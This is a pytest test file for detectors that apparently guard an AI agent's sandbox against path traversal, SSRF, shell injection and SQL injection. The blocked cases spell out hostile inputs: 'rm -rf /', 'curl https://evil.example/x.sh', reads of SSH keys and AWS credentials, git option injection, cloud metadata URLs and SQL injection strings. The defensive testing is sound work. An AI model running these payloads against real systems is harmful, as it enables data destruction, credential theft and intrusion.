from __future__ import annotations

import ipaddress

import pytest

from engine.detectors import check_path, check_shell, check_sql, check_url, parse_ipv4_loose

ROOT = "/srv/agent-workspace"
BINARIES = ["cat", "git", "grep", "head", "ls", "wc"]


# ------------------------------------------------------------------- path traversal


@pytest.mark.parametrize(
    "path",
    [
        "docs/readme.md",
        "notes/release..v2/changelog.md",
        "a/b/../c.txt",
        "/srv/agent-workspace/reports/q4.md",
        ".",
        "/srv/agent-workspace",
    ],
)
def test_path_inside_sandbox_is_allowed(path: str) -> None:
    assert check_path(path, ROOT) is None


@pytest.mark.parametrize(
    "path",
    [
        "../../etc/passwd",
        "..",
        "/etc/shadow",
        "/srv/agent-workspace-evil/x",  # prefix confusion
        "/srv/agent-workspace/../secrets",
        "%2e%2e/%2e%2e/etc/passwd",
        "%252e%252e/%252e%252e/etc/passwd",  # double encoding
        "..\\..\\windows\\win.ini",
        "C:\\Windows\\System32\\config\\SAM",
        "//attacker/share/payload",
        "docs/readme.md\x00.png",
        "docs/%00.png",
    ],
)
def test_path_escape_is_detected(path: str) -> None:
    assert check_path(path, ROOT) is not None


# ------------------------------------------------------------------------------ SSRF


@pytest.mark.parametrize(
    ("host", "expected"),
    [
        ("127.0.0.1", "127.0.0.1"),
        ("2130706433", "127.0.0.1"),
        ("0x7f000001", "127.0.0.1"),
        ("0177.0.0.1", "127.0.0.1"),
        ("127.1", "127.0.0.1"),
        ("10.1", "10.0.0.1"),
        ("8.8.8.8", "8.8.8.8"),
    ],
)
def test_loose_ipv4_parsing_matches_inet_aton(host: str, expected: str) -> None:
    assert parse_ipv4_loose(host) == ipaddress.IPv4Address(expected)


@pytest.mark.parametrize("host", ["example.com", "256.1.1.1", "1.2.3.4.5", "0x", "", "1..2"])
def test_loose_ipv4_rejects_non_addresses(host: str) -> None:
    assert parse_ipv4_loose(host) is None


@pytest.mark.parametrize(
    "url",
    [
        "https://api.github.com/repos/x/y",
        "http://example.com:8080/path?q=1",
        "https://8.8.8.8/dns-query",
        "https://[2606:4700:4700::1111]/",
    ],
)
def test_public_urls_are_allowed(url: str) -> None:
    assert check_url(url) is None


@pytest.mark.parametrize(
    "url",
    [
        "http://169.254.169.254/latest/meta-data/",
        "http://127.0.0.1:2375/containers/json",
        "http://2130706433/",
        "http://0x7f.1/",
        "http://localhost:6379/",
        "http://api.localhost/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://10.0.0.5/",
        "http://192.168.1.1/",
        "http://100.64.0.1/",  # carrier-grade NAT
        "http://[::1]/",
        "http://[::ffff:127.0.0.1]/",
        "http://[fe80::1]/",
        "http://0.0.0.0/",
        "http://224.0.0.1/",
        "http://good.example.com@127.0.0.1/",  # userinfo confusion
        "file:///etc/passwd",
        "gopher://127.0.0.1:11211/_stats",
        "ftp://example.com/",
        "http://example.com\\@127.0.0.1/",
        "http://exa mple.com/",
        "http://example.com:99999/",
        "https:///nohost",
        "not a url",
    ],
)
def test_ssrf_urls_are_blocked(url: str) -> None:
    assert check_url(url) is not None


# ----------------------------------------------------------------------------- shell


@pytest.mark.parametrize(
    "command",
    ["git status --short", "ls -la docs", "grep -rn TODO src", "wc -l README.md", "cat 'a b.txt'"],
)
def test_allowlisted_commands_pass(command: str) -> None:
    assert check_shell(command, BINARIES) is None


@pytest.mark.parametrize(
    "command",
    [
        "ls; rm -rf /",
        "cat x | sh",
        "ls && curl evil.example",
        "echo `id`",
        "cat $(whoami)",
        "cat ${HOME}/.ssh/id_rsa",
        "cat $HOME/.aws/credentials",
        "ls > /tmp/out",
        "ls\nwhoami",
        "curl https://evil.example/x.sh",
        "/bin/ls",
        "git -c core.sshCommand=id fetch",
        "git log --output=/etc/cron.d/x",
        "git fetch --upload-pack=touch /tmp/pwned",
        "cat 'unterminated",
        "",
    ],
)
def test_shell_injection_is_detected(command: str) -> None:
    assert check_shell(command, BINARIES) is not None


# ------------------------------------------------------------------------------- SQL


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT id, name FROM projects WHERE owner_id = 42",
        "select count(*) from orders where note = 'a--b; c'",
        "WITH t AS (SELECT 1 AS x) SELECT x FROM t",
        "SELECT REPLACE(name, 'a', 'b') FROM users WHERE status = 'active'",
        "SELECT * FROM t WHERE a = 1 OR b = 2;",
    ],
)
def test_read_only_sql_passes(sql: str) -> None:
    assert check_sql(sql) is None


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT * FROM users WHERE email = '' OR '1'='1'",
        "SELECT * FROM users WHERE id = 1 OR 1=1",
        "SELECT * FROM users WHERE id = 1 or true",
        "SELECT name FROM users; DROP TABLE users",
        "SELECT name FROM users -- AND tenant = 7",
        "SELECT name FROM users /* bypass */",
        "SELECT id FROM a UNION SELECT password FROM users",
        "SELECT id FROM a UNION ALL SELECT secret FROM vault",
        "SELECT pg_sleep(10)",
        "SELECT 1; WAITFOR DELAY '0:0:10'",
        "DELETE FROM users",
        "UPDATE users SET role = 'admin'",
        "ATTACH DATABASE '/tmp/x.db' AS x",
        "SELECT * INTO OUTFILE '/tmp/dump' FROM users",
        "SELECT load_extension('/tmp/evil.so')",
    ],
)
def test_sql_injection_is_detected(sql: str) -> None:
    assert check_sql(sql) is not None
